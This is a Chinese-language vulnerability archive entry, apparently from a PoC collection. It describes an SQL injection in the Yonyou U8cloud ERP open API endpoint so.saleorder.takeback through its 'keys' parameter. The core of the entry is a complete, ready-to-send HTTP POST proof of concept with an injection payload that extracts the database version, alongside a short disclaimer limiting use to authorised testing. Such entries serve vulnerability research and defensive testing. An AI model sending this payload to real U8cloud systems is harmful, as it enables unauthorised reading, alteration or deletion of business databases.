---
title: 用友U8cloud /u8cloud/openapi/so.saleorder.takeback SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友U8cloud
published: '2026-03-13'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/D3Z3kYTHD8gn3nHKdJppfH795eVqt9l6v5G6IQthisq4dAsTdGH9c274_1kbbIkY9JU0N__2X-Pe_bkkYjxn9sdz6kU7MnSMu_zsV1c3GHlSLXPZ69TeExrI
references:
- https://www.ddpoc.com/DVB-2026-10947.html
- https://bdziyi.com/66683/
- https://ddpoc.com/DVB-2024-8253.html
- https://stemcellsclinical.com/vulnerability?page=4
---

# 用友U8cloud /u8cloud/openapi/so.saleorder.takeback SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D3Z3kYTHD8gn3nHKdJppfH795eVqt9l6v5G6IQthisq4dAsTdGH9c274_1kbbIkY9JU0N__2X-Pe_bkkYjxn9sdz6kU7MnSMu_zsV1c3GHlSLXPZ69TeExrI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友U8cloud
- **收录日期**：2026-03-13
- **PoC 状态**：Public

## 描述

用友U8cloud是一款面向成长型企业的云ERP管理软件。其开放接口 /u8cloud/openapi/so.saleorder.takeback 在接收和处理用户输入的 keys参数时，未对输入内容进行充分的过滤和校验，导致攻击者能够构造恶意的SQL语句并注入到数据库查询中。成功利用此漏洞的攻击者可以执行非授权的数据库操作，从而窃取、篡改或删除存储在数据库中的业务敏感信息，对企业的核心数据资产构成严重威胁。

## PoC

```http
POST /u8cloud/openapi/so.saleorder.takeback?appcode=huo&isEncrypt=N HTTP/1.1
Host: 
Content-Type: application/json
Content-Length: 109
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Connection: close
Accept-Encoding: gzip

{
    "pk_proposer": "1",
    "operator": "1",
    "pk_corp": "1",
    "keys": ["1'and 1=@@VERSION--"]
}
```

独立文件：[`pocs/2026/2026_用友u8cloud-u8cloud-openapi-so-saleorder-takeback-sql-注入漏洞.http`](../../pocs/2026/2026_用友u8cloud-u8cloud-openapi-so-saleorder-takeback-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.ddpoc.com/DVB-2026-10947.html
- https://bdziyi.com/66683/
- https://ddpoc.com/DVB-2024-8253.html
- https://stemcellsclinical.com/vulnerability?page=4
